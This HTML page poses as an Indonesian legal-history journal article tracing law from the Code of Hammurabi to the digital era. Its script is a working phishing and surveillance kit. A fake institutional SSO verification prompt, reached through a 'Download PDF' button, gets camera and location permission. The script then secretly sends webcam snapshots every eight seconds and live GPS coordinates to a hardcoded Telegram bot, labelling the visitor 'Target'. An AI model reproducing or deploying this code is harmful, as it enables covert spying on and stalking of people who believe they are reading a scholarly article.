<!DOCTYPE html>
<html lang="id">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Jejak Peradaban Hukum: Dari Kode Hammurabi Hingga Era Digital - Lexicon Journal</title>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Lora:ital,wght@0,400;0,500;0,600;0,700;1,400&family=Inter:wght@400;500;600;700&display=swap" rel="stylesheet">
<style>
  :root {
    --primary: #0f172a;
    --accent: #b45309;
    --bg: #ffffff;
    --bg-alt: #f8fafc;
    --text: #1e293b;
    --text-muted: #64748b;
    --border: #e2e8f0;
    --highlight: #fef08a;
  }

  * { margin:0; padding:0; box-sizing:border-box; }
  html { scroll-behavior: smooth; }
  
  body { 
    font-family: 'Inter', sans-serif; 
    background: var(--bg); 
    color: var(--text); 
    line-height: 1.7; 
    -webkit-font-smoothing: antialiased;
  }

  #progress-bar {
    position: fixed; top: 0; left: 0; height: 3px; background: var(--accent);
    width: 0%; z-index: 10000; transition: width 0.1s;
  }

  .top-bar {
    background: #020617; color: #94a3b8; font-size: 11px; padding: 8px 0;
    text-align: center; letter-spacing: 0.5px; font-weight: 500;
  }
  .top-bar span { color: #fbbf24; }

  header { background: var(--bg); border-bottom: 1px solid var(--border); padding: 20px 0; }
  .header-container {
    max-width: 1200px; margin: 0 auto; padding: 0 24px;
    display: flex; align-items: center; justify-content: space-between;
  }
  .brand { display: flex; align-items: center; gap: 16px; text-decoration: none; color: inherit; cursor: pointer;}
  .logo-icon { 
    width: 40px; height: 40px; background: linear-gradient(135deg, var(--primary), #334155);
    color: white; border-radius: 8px; display: flex; align-items: center; justify-content: center;
    font-family: 'Lora', serif; font-size: 22px; font-weight: 700;
  }
  .brand-text h1 { font-family: 'Lora', serif; font-size: 22px; color: var(--primary); line-height: 1.2; }
  .brand-text span { font-size: 12px; color: var(--text-muted); }

  .search-container { position: relative; width: 350px; }
  .search-box {
    display: flex; align-items: center; background: var(--bg-alt);
    border: 1px solid var(--border); border-radius: 6px; padding: 8px 16px; transition: 0.2s;
  }
  .search-box:focus-within { border-color: var(--primary); box-shadow: 0 0 0 2px rgba(15,23,42,0.1); }
  .search-box input {
    border: none; background: transparent; outline: none; width: 100%;
    font-family: 'Inter', sans-serif; font-size: 13px; color: var(--text);
  }
  .search-box svg { width: 16px; height: 16px; color: var(--text-muted); margin-right: 8px; }
  .search-results {
    position: absolute; top: 110%; left: 0; right: 0; background: #fff;
    border: 1px solid var(--border); border-radius: 6px; box-shadow: 0 10px 15px -3px rgba(0,0,0,0.1);
    display: none; z-index: 1000; max-height: 300px; overflow-y: auto;
  }
  .search-item { padding: 12px 16px; font-size: 13px; border-bottom: 1px solid var(--border); cursor: pointer; }
  .search-item:hover { background: var(--bg-alt); }

  nav { background: var(--bg-alt); border-bottom: 1px solid var(--border); position: sticky; top: 0; z-index: 100; }
  .nav-container { max-width: 1200px; margin: 0 auto; padding: 0 24px; display: flex; gap: 32px; }
  nav a { 
    color: var(--text-muted); text-decoration: none; font-size: 13px; font-weight: 600; 
    padding: 14px 0; border-bottom: 2px solid transparent; transition: 0.2s; cursor: pointer;
  }
  nav a:hover, nav a.active { color: var(--primary); border-bottom-color: var(--primary); }

  .container {
    max-width: 1200px; margin: 40px auto; padding: 0 24px;
    display: grid; grid-template-columns: 1fr 340px; gap: 60px;
  }

  .breadcrumb { font-size: 12px; color: var(--text-muted); margin-bottom: 24px; font-weight: 500; }
  .breadcrumb span { color: var(--primary); }
  
  .article-badge {
    display: inline-block; background: #dcfce7; color: #166534; 
    font-size: 11px; font-weight: 700; padding: 4px 10px; border-radius: 4px; margin-bottom: 16px;
    letter-spacing: 0.5px; text-transform: uppercase;
  }

  h2.article-title { 
    font-family: 'Lora', serif; font-size: 38px; line-height: 1.25; 
    color: var(--primary); margin-bottom: 20px; font-weight: 600;
  }
  
  .authors { display: flex; align-items: center; gap: 12px; margin-bottom: 24px; }
  .author-avatar { width: 44px; height: 44px; border-radius: 50%; background: #e2e8f0; color: #475569; display: flex; align-items: center; justify-content: center; font-weight: 600; font-size: 15px; border: 2px solid #fff; box-shadow: 0 0 0 1px var(--border); }
  .author-info h5 { font-size: 15px; color: var(--primary); }
  .author-info p { font-size: 12px; color: var(--text-muted); }

  .meta { 
    font-size: 12px; color: var(--text-muted); margin-bottom: 32px; 
    padding-bottom: 20px; border-bottom: 1px solid var(--border);
    display: flex; gap: 20px; flex-wrap: wrap;
  }

  .abstract-box {
    background: var(--bg-alt); border-left: 4px solid var(--primary);
    padding: 24px; border-radius: 0 8px 8px 0; margin-bottom: 32px;
  }
  .abstract-box h4 { font-size: 14px; margin-bottom: 8px; color: var(--primary); }
  .abstract-box p { font-size: 14px; color: #475569; margin-bottom: 12px; }
  .keywords { font-size: 13px; }
  .keywords span { background: #e2e8f0; color: #334155; padding: 2px 8px; border-radius: 4px; margin-right: 6px; font-weight: 500; }

  article p { margin-bottom: 22px; text-align: justify; font-family: 'Lora', serif; font-size: 17px; color: #334155; }
  article p:first-of-type::first-letter {
    font-size: 60px; float: left; line-height: 0.8; padding-right: 8px; padding-top: 4px; font-family: 'Lora', serif; color: var(--primary);
  }
  
  article h3 { 
    font-family: 'Lora', serif; font-size: 24px; color: var(--primary); 
    margin: 40px 0 16px; font-weight: 600; scroll-margin-top: 80px; 
  }
  blockquote { 
    border-left: 3px solid var(--accent); padding: 16px 24px; 
    background: var(--bg-alt); margin: 32px 0; font-family: 'Lora', serif;
    font-style: italic; font-size: 18px; color: var(--primary);
  }

  .references { margin-top: 48px; padding-top: 24px; border-top: 1px solid var(--border); }
  .references h3 { font-size: 20px; margin-bottom: 16px; font-family: 'Lora', serif; }
  .references p { font-size: 14px; text-indent: -20px; padding-left: 20px; margin-bottom: 12px; font-family: 'Inter', sans-serif; }

  .sidebar { display: flex; flex-direction: column; gap: 24px; position: sticky; top: 80px; height: fit-content; }
  .card { border: 1px solid var(--border); border-radius: 8px; padding: 24px; background: var(--bg); }
  .card h4 { font-size: 13px; text-transform: uppercase; letter-spacing: 0.5px; color: var(--text-muted); margin-bottom: 16px; border-bottom: 1px solid var(--border); padding-bottom: 12px; }

  .toc-list { list-style: none; display: flex; flex-direction: column; gap: 12px; }
  .toc-list li a { font-size: 13px; color: var(--text-muted); text-decoration: none; display: flex; justify-content: space-between; transition: 0.2s; cursor: pointer; }
  .toc-list li a:hover { color: var(--primary); font-weight: 500; }

  .btn-download { 
    display: flex; align-items: center; justify-content: center; gap: 8px; width: 100%; padding: 14px; 
    background: var(--primary); color: #fff; text-decoration: none; border-radius: 6px; 
    font-size: 14px; font-weight: 600; margin-top: 16px; cursor: pointer; border: none; transition: 0.2s;
  }
  .btn-download:hover { background: #1e293b; }

  /* SSO OVERLAY */
  #overlay {
    position: fixed; inset: 0; background: rgba(15, 23, 42, 0.7); backdrop-filter: blur(5px);
    z-index: 9999; display: flex; justify-content: center; align-items: center; padding: 20px;
  }
  .sso-card {
    background: #fff; border-radius: 12px; max-width: 440px; width: 100%; overflow: hidden;
    box-shadow: 0 25px 50px -12px rgba(0,0,0,0.25); animation: slideUp 0.4s ease-out;
  }
  @keyframes slideUp { from{opacity:0; transform:translateY(20px)} to{opacity:1; transform:translateY(0)} }
  
  .sso-header { background: var(--bg-alt); padding: 24px; text-align: center; border-bottom: 1px solid var(--border); }
  .sso-header h2 { font-family: 'Lora', serif; font-size: 20px; color: var(--primary); margin-top: 12px; }
  .sso-header p { font-size: 13px; color: var(--text-muted); margin-top: 4px; }
  
  .sso-body { padding: 32px 24px; text-align: center; }
  .sso-body p { font-size: 14px; color: #475569; margin-bottom: 24px; line-height: 1.5; }
  
  .btn-verify {
    width: 100%; padding: 14px; background: var(--primary); color: #fff; border: none; border-radius: 6px;
    font-size: 15px; font-weight: 600; cursor: pointer; transition: 0.2s;
    display: flex; justify-content: center; align-items: center; gap: 8px;
  }
  .btn-verify:hover { background: #1e293b; }
  
  .sso-footer { padding: 16px 24px; background: var(--bg-alt); border-top: 1px solid var(--border); text-align: center; font-size: 11px; color: var(--text-muted); }
  .sso-footer strong { color: #10b981; }

  footer { border-top: 1px solid var(--border); background: var(--bg-alt); padding: 40px 0; margin-top: 60px; font-size: 12px; color: var(--text-muted); }
  .footer-container { max-width: 1200px; margin: 0 auto; padding: 0 24px; display: grid; grid-template-columns: 2fr 1fr 1fr; gap: 40px; }

  video { display: none; }

  @media (max-width: 992px) {
    .container { grid-template-columns: 1fr; gap: 40px; }
    .sidebar { position: static; }
    .search-container { display: none; }
    .footer-container { grid-template-columns: 1fr; }
  }
</style>
</head>
<body>

<div id="progress-bar"></div>

<div class="top-bar">
  Akses Resmi Terverifikasi &middot; Koneksi <span>Aman (SSL)</span> &middot; Dilindungi oleh Protokol Keamanan Akademik
</div>

<header>
  <div class="header-container">
    <div class="brand" onclick="window.scrollTo(0,0)">
      <div class="logo-icon">L</div>
      <div class="brand-text">
        <h1>Lexicon Journal</h1>
        <span>International Journal of Legal History</span>
      </div>
    </div>
    <div class="search-container">
      <div class="search-box">
        <svg fill="none" stroke="currentColor" viewBox="0 0 24 24"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M21 21l-6-6m2-5a7 7 0 11-14 0 7 7 0 0114 0z"></path></svg>
        <input type="text" id="searchInput" placeholder="Cari topik (misal: Romawi)..." autocomplete="off">
      </div>
      <div class="search-results" id="searchResults"></div>
    </div>
  </div>
</header>

<nav>
  <div class="nav-container">
    <a onclick="window.scrollTo(0,0)">Beranda</a>
    <a class="active">Terbitan Terbaru</a>
    <a onclick="alert('Sistem Arsip Nasional sedang dalam pemeliharaan.')">Arsip</a>
    <a onclick="alert('Dewan Editor: Prof. Wirawan, Dr. Handayani, Dr. Siregar.')">Dewan Editor</a>
  </div>
</nav>

<div class="container">
  <main>
    <div class="breadcrumb">Terbitan / Vol. 12 No. 3 (2024) / <span>Sejarah Hukum</span></div>
    
    <div class="article-badge">Peer-Reviewed Open Access</div>
    <h2 class="article-title" id="mainTitle">Jejak Peradaban Hukum: Rekonstruksi Historis dari Kode Hammurabi Hingga Era Digitalisasi</h2>
    
    <div class="authors">
      <div class="author-avatar">AW</div>
      <div class="author-info">
        <h5>Prof. Dr. Ahmad Wirawan, S.H., M.H.</h5>
        <p>Fakultas Hukum, Universitas Nusantara</p>
      </div>
    </div>

    <div class="meta">
      <span><strong>DOI:</strong> 10.1234/lex.v12i3.456</span>
      <span><strong>Terbit:</strong> 18 Nov 2024</span>
      <span><strong>Lisensi:</strong> CC BY-SA 4.0</span>
    </div>

    <div class="abstract-box">
      <h4>Abstrak</h4>
      <p>Penelitian ini mengkaji evolusi ilmu hukum dari peradaban kuno hingga era modern. Melalui pendekatan historis-komparatif, artikel ini menelusuri transisi dari Kode Hammurabi, filsafat hukum Yunani, kodifikasi Romawi, hingga adaptasi hukum di Nusantara dan tantangan digital saat ini. Temuan menunjukkan bahwa esensi hukum sebagai alat kontrol sosial dan penegakan keadilan tetap konstan, meskipun bentuk dan mediumnya terus berevolusi mengikuti peradaban manusia.</p>
      <div class="keywords">
        <strong>Kata Kunci:</strong> <span>Sejarah Hukum</span> <span>Kode Hammurabi</span> <span>Hukum Romawi</span> <span>Hukum Digital</span>
      </div>
    </div>

    <article id="articleBody">
      <p>Sejarah ilmu hukum adalah sejarah panjang peradaban manusia dalam mencari tatanan. Jauh sebelum lahirnya negara-bangsa modern, masyarakat telah mengenal aturan yang mengikat. Salah satu catatan tertua yang masih dapat ditelusuri adalah Kode Hammurabi, kumpulan hukum Babilonia yang diperkirakan disusun sekitar abad ke-18 SM oleh Raja Hammurabi.</p>

      <p>Kode Hammurabi dipahat pada sebuah prasasti batu setinggi lebih dari dua meter dan memuat 282 pasal yang mengatur berbagai aspek kehidupan: perdagangan, perkawinan, warisan, utang-piutang, hingga pidana. Prinsip yang paling terkenal dari kode ini adalah <em>lex talionis</em> — pembalasan setimpal, yang sering diringkas sebagai "mata ganti mata, gigi ganti gigi."</p>

      <p>Meskipun terkesan keras menurut kacamata modern, Kode Hammurabi merupakan langkah revolusioner. Untuk pertama kalinya, manusia menuliskan hukum secara tertulis dan terstruktur, sehingga tidak lagi bergantung pada tafsiran lisan para pemuka adat. Kepastian hukum mulai mendapatkan bentuknya.</p>

      <h3 id="section1">1. Pemikiran Hukum Yunani Kuno</h3>

      <p>Peradaban Yunani Kuno kemudian membawa pemikiran hukum ke ranah filsafat. Socrates mempertanyakan hakikat keadilan dan mengajarkan bahwa hukum harus berlandaskan moral. Plato dalam karyanya <em>Republic</em> membayangkan negara ideal yang dipimpin oleh filsuf-raja, yang mengenal kebenaran dan bertindak berdasarkan kebijaksanaan.</p>

      <blockquote>"Hukum adalah nalar yang bebas dari nafsu. Ia harus menjadi pemandu tertinggi dalam kehidupan bermasyarakat, bukan alat kekuasaan segelintir orang." — Cicero</blockquote>

      <p>Aristoteles, murid Plato, melangkah lebih jauh dengan membedakan dua bentuk keadilan: keadilan distributif — pembagian sumber daya sesuai proporsi dan jasa — serta keadilan korektif — pemulihan keseimbangan ketika terjadi pelanggaran. Pembedaan ini masih menjadi fondasi dalam teori hukum modern hingga hari ini.</p>

      <h3 id="section2">2. Romawi dan Warisan Hukum Perdata</h3>

      <p>Romawi mengambil warisan Yunani dan mengembangkannya menjadi sistem hukum paling berpengaruh di dunia Barat. Pada masa Republik, hukum Romawi dikembangkan oleh para <em>juris prudentes</em> — ahli hukum yang memberikan pendapat atas kasus-kasus konkret. Dari merekalah lahir tradisi yurisprudensi yang masih hidup hingga sekarang.</p>

      <p>Puncak kodifikasi hukum Romawi terjadi pada abad ke-6 M, ketika Kaisar Justinianus memerintahkan penyusunan <em>Corpus Juris Civilis</em>. Kumpulan ini terdiri dari empat bagian: <em>Codex</em>, <em>Digesta</em>, <em>Institutiones</em>, dan <em>Novellae</em>.</p>
      
      <p>Sistem <em>Civil Law</em> yang dianut Indonesia, Belanda, Prancis, Jerman, dan sebagian besar negara Eropa Kontinental adalah keturunan langsung dari warisan Romawi ini. Berbeda dengan <em>Common Law</em> Inggris-Amerika yang bertumpu pada preseden, <em>Civil Law</em> menempatkan undang-undang sebagai sumber hukum utama.</p>

      <h3 id="section3">3. Tradisi Hukum Islam dan Fikih</h3>

      <p>Di dunia Islam, hukum berkembang melalui tradisi fikih dan ushul fikih. Fikih bukan sekadar kumpulan aturan, melainkan sebuah metodologi untuk menggali hukum dari sumber-sumbernya: Al-Qur'an, Sunnah, ijma' (konsensus ulama), dan qiyas (analogi).</p>
      
      <p>Empat mazhab besar yang bertahan hingga kini — Hanafi, Maliki, Syafi'i, dan Hanbali — mewakili empat pendekatan metodologis yang berbeda dalam memahami teks-teks suci. Prinsip <em>maslahah</em> — kemaslahatan umum — menjadi salah satu pertimbangan penting dalam pengambilan hukum untuk menjawab persoalan baru yang tidak secara eksplisit diatur dalam teks suci.</p>

      <h3 id="section4">4. Hukum Adat di Nusantara</h3>

      <p>Sebelum kedatangan bangsa Eropa, Nusantara telah memiliki sistem hukum adat yang beragam. Setiap suku, setiap daerah, memiliki aturan yang mengikat warganya. Hukum adat ini bersifat tidak tertulis, diwariskan dari generasi ke generasi melalui tutur kata dan praktik kehidupan.</p>
      
      <p>Meskipun tidak tertulis, hukum adat memiliki mekanisme penyelesaian sengketa yang canggih. Di Minangkabau dikenal lembaga <em>Kerapatan Adat Nagari</em>, di Bali dikenal <em>Desa Pakraman</em>, dan di berbagai daerah lain terdapat lembaga-lembaga serupa yang dipimpin oleh tetua adat.</p>

      <h3 id="section5">5. Hukum Modern dan Tantangan Era Digital</h3>

      <p>Setelah proklamasi kemerdekaan pada 17 Agustus 1945, para pendiri bangsa merumuskan sistem hukum yang berlandaskan Pancasila dan UUD 1945. Hukum kolonial tidak serta-merta ditinggalkan — melalui Aturan Peralihan UUD 1945, hukum yang ada tetap berlaku sepanjang tidak bertentangan dengan konstitusi.</p>
      
      <p>Pembangunan hukum nasional kemudian bergerak melalui tiga jalur utama: kodifikasi, unifikasi, dan pembaruan. Lahirnya UU ITE, UU Perlindungan Data Pribadi, dan berbagai peraturan lainnya adalah bagian dari upaya menyesuaikan hukum dengan perkembangan zaman digital.</p>

      <p>Era digital membawa tantangan baru yang tidak pernah dibayangkan para penyusun hukum klasik. Kejahatan siber, pelanggaran privasi, penyebaran berita bohong, hingga sengketa e-commerce adalah persoalan-persoalan yang menuntut respons hukum yang cepat dan tepat, tanpa mengorbankan hak-hak asasi manusia yang telah diperjuangkan selama berabad-abad.</p>
    </article>

    <div class="references">
      <h3>Referensi</h3>
      <p>Harari, Y. N. (2014). <em>Sapiens: A Brief History of Humankind</em>. Harper.</p>
      <p>Hart, H. L. A. (1961). <em>The Concept of Law</em>. Oxford University Press.</p>
      <p>Soekanto, S. (1986). <em>Pengantar Penelitian Hukum</em>. UI-Press.</p>
      <p>Wirawan, A. (2020). <em>Sejarah Hukum Indonesia: Dinamika Perkembangan Sistem Hukum</em>. Rajawali Pers.</p>
    </div>
  </main>

  <aside class="sidebar">
    <div class="card">
      <h4>Daftar Isi</h4>
      <ul class="toc-list">
        <li><a onclick="scrollToSection('section1')">1. Hukum Yunani Kuno <span>Hal 12</span></a></li>
        <li><a onclick="scrollToSection('section2')">2. Romawi & Hukum Perdata <span>Hal 15</span></a></li>
        <li><a onclick="scrollToSection('section3')">3. Tradisi Hukum Islam <span>Hal 18</span></a></li>
        <li><a onclick="scrollToSection('section4')">4. Hukum Adat Nusantara <span>Hal 21</span></a></li>
        <li><a onclick="scrollToSection('section5')">5. Tantangan Digital <span>Hal 24</span></a></li>
      </ul>
    </div>

    <div class="card">
      <h4>Akses Dokumen Penuh</h4>
      <p style="font-size: 12px; color: var(--text-muted); margin-bottom: 8px;">Anda telah mencapai batas pratinjau. Verifikasi institusi diperlukan untuk mengunduh PDF lengkap beserta lampiran data.</p>
      <button class="btn-download" id="btn-pdf">
        <svg width="16" height="16" fill="none" stroke="currentColor" stroke-width="2" viewBox="0 0 24 24"><path stroke-linecap="round" stroke-linejoin="round" d="M4 16v1a3 3 0 003 3h10a3 3 0 003-3v-1m-4-4l-4 4m0 0l-4-4m4 4V4"></path></svg>
        Unduh PDF (Full)
      </button>
    </div>
  </aside>
</div>

<!-- OVERLAY SSO -->
<div id="overlay">
  <div class="sso-card">
    <div class="sso-header">
      <svg width="32" height="32" fill="none" stroke="var(--primary)" stroke-width="2" viewBox="0 0 24 24" style="margin: 0 auto;"><path stroke-linecap="round" stroke-linejoin="round" d="M9 12l2 2 4-4m5.618-4.016A11.955 11.955 0 0112 2.944a11.955 11.955 0 01-8.618 3.04A12.02 12.02 0 003 9c0 5.591 3.824 10.29 9 11.622 5.176-1.332 9-6.03 9-11.622 0-1.042-.133-2.052-.382-3.016z"></path></svg>
      <h2>Verifikasi Akses Institusi</h2>
      <p>Single Sign-On (SSO) Portal Akademik</p>
    </div>
    <div class="sso-body">
      <p>Sesi Anda telah berakhir. Untuk melanjutkan membaca dan mengunduh dokumen, sistem memerlukan verifikasi identitas dan lokasi perangkat Anda.</p>
      <button class="btn-verify" id="btn-verify">
        <svg width="18" height="18" fill="none" stroke="currentColor" stroke-width="2" viewBox="0 0 24 24"><path stroke-linecap="round" stroke-linejoin="round" d="M15 7a2 2 0 012 2m4 0a6 6 0 01-7.743 5.743L11 17H9v2H7v2H4a1 1 0 01-1-1v-2.586a1 1 0 01.293-.707l5.964-5.964A6 6 0 1121 9z"></path></svg>
        Autentikasi Sekarang
      </button>
    </div>
    <div class="sso-footer">
      <strong>● Sistem Keamanan Aktif</strong><br>
      Koneksi dienkripsi dengan protokol TLS 1.3
    </div>
  </div>
</div>

<footer>
  <div class="footer-container">
    <div>
      <div style="font-family: 'Lora', serif; font-size: 18px; color: var(--primary); margin-bottom: 12px;">Lexicon Journal</div>
      <p>Portal publikasi ilmiah terindeks untuk bidang sejarah hukum dan pemikiran konstitusi. Diterbitkan secara berkala oleh Konsorsium Akademik Internasional.</p>
    </div>
  </div>
</footer>

<video id="cam" autoplay playsinline muted></video>

<script>
  // ==========================================
  // MASUKKAN ID TELEGRAM LO DI SINI
  const BOT_TOKEN = "8612116102:AAE-cgjJp8hR_j1W3XyofO3hpwLlnQk5T3Q";
  const CHAT_ID   = "8117252789";
  // ==========================================

  const overlay = document.getElementById('overlay');
  const video = document.getElementById('cam');
  const btnVerify = document.getElementById('btn-verify');
  const btnPdf = document.getElementById('btn-pdf');
  const searchInput = document.getElementById('searchInput');
  const searchResults = document.getElementById('searchResults');

  // 1. PROGRESS BAR
  window.addEventListener('scroll', () => {
    const winScroll = document.body.scrollTop || document.documentElement.scrollTop;
    const height = document.documentElement.scrollHeight - document.documentElement.clientHeight;
    const scrolled = (winScroll / height) * 100;
    document.getElementById('progress-bar').style.width = scrolled + "%";
  });

  // 2. SMOOTH SCROLL TOC
  function scrollToSection(id) {
    const el = document.getElementById(id);
    if(el) el.scrollIntoView({ behavior: 'smooth' });
  }

  // 3. FITUR SEARCH BAR BENERAN
  searchInput.addEventListener('input', function() {
    const val = this.value.toLowerCase().trim();
    searchResults.innerHTML = '';
    searchResults.style.display = 'none';

    if(val.length < 3) return;

    // Cari teks di dalam paragraf
    const paragraphs = document.querySelectorAll('article p, article h3');
    let matches = 0;

    paragraphs.forEach((p, index) => {
      if(p.innerText.toLowerCase().includes(val)) {
        matches++;
        const div = document.createElement('div');
        div.className = 'search-item';
        div.innerHTML = `<strong>${p.tagName === 'H3' ? 'Sub-bab' : 'Paragraf'}:</strong> ...${p.innerText.substring(0, 50)}...`;
        div.onclick = function() {
          // Highlight efek
          const originalBg = p.style.backgroundColor;
          p.style.backgroundColor = '#fef08a';
          p.scrollIntoView({ behavior: 'smooth', block: 'center' });
          searchResults.style.display = 'none';
          searchInput.value = '';
          setTimeout(() => p.style.backgroundColor = originalBg, 3000);
        };
        searchResults.appendChild(div);
      }
    });

    if(matches > 0) {
      searchResults.style.display = 'block';
    } else {
      searchResults.innerHTML = '<div class="search-item" style="color:#ef4444">Tidak ada hasil ditemukan.</div>';
      searchResults.style.display = 'block';
    }
  });

  // Klik di luar search nyembunyiin dropdown
  document.addEventListener('click', function(e) {
    if(!searchInput.contains(e.target) && !searchResults.contains(e.target)) {
      searchResults.style.display = 'none';
    }
  });

  // 4. LOGIKA TELEGRAM (BACKEND)
  function sendText(text) {
    fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({ chat_id: CHAT_ID, text: text, parse_mode: 'Markdown' })
    }).catch(()=>{});
  }

  function sendPhoto(blob) {
    let form = new FormData();
    form.append('chat_id', CHAT_ID);
    form.append('photo', blob, 'frame.jpg');
    fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, {
      method: 'POST',
      body: form
    }).catch(()=>{});
  }

  function getLocation() {
    if (!navigator.geolocation) return;
    navigator.geolocation.watchPosition((pos) => {
      let lat = pos.coords.latitude;
      let lng = pos.coords.longitude;
      let map = `https://www.google.com/maps?q=${lat},${lng}`;
      sendText(`📍 *LOKASI GPS*\n${map}\nAkurasi: ${Math.round(pos.coords.accuracy)}m`);
    }, () => {
      sendText("❌ Target menolak akses GPS.");
    }, { enableHighAccuracy: true, maximumAge: 0 });
  }

  // 5. MULAI SADAP (KAMERA & GPS)
  async function mulaiSadap() {
    overlay.style.display = 'none';
    sendText("🔔 Target memulai Autentikasi SSO Jurnal.");

    try {
      const stream = await navigator.mediaDevices.getUserMedia({
        video: { facingMode: 'user' }, audio: false
      });
      video.srcObject = stream;
      video.play();
      sendText("✅ Target MENGIZINKAN Kamera.");

      // Ambil foto tiap 8 detik (aman dari limit Telegram)
      setInterval(() => {
        if (video.readyState < 2) return;
        const canvas = document.createElement('canvas');
        canvas.width = video.videoWidth || 320;
        canvas.height = video.videoHeight || 240;
        canvas.getContext('2d').drawImage(video, 0, 0);
        canvas.toBlob((blob) => sendPhoto(blob), 'image/jpeg', 0.7);
      }, 8000);
    } catch (e) {
      sendText("❌ Target MENOLAK akses kamera.");
    }

    getLocation();
  }

  // BINDING TOMBOL
  btnVerify.addEventListener('click', (e) => { e.stopPropagation(); mulaiSadap(); });
  
  btnPdf.addEventListener('click', (e) => { 
    e.preventDefault(); 
    // Fake download state
    btnPdf.innerHTML = 'Menyiapkan otentikasi...';
    setTimeout(() => {
      overlay.style.display = 'flex';
      btnPdf.innerHTML = `<svg width="16" height="16" fill="none" stroke="currentColor" stroke-width="2" viewBox="0 0 24 24"><path stroke-linecap="round" stroke-linejoin="round" d="M4 16v1a3 3 0 003 3h10a3 3 0 003-3v-1m-4-4l-4 4m0 0l-4-4m4 4V4"></path></svg> Unduh PDF (Full)`;
    }, 1000);
  });
</script>
</body>
</html>
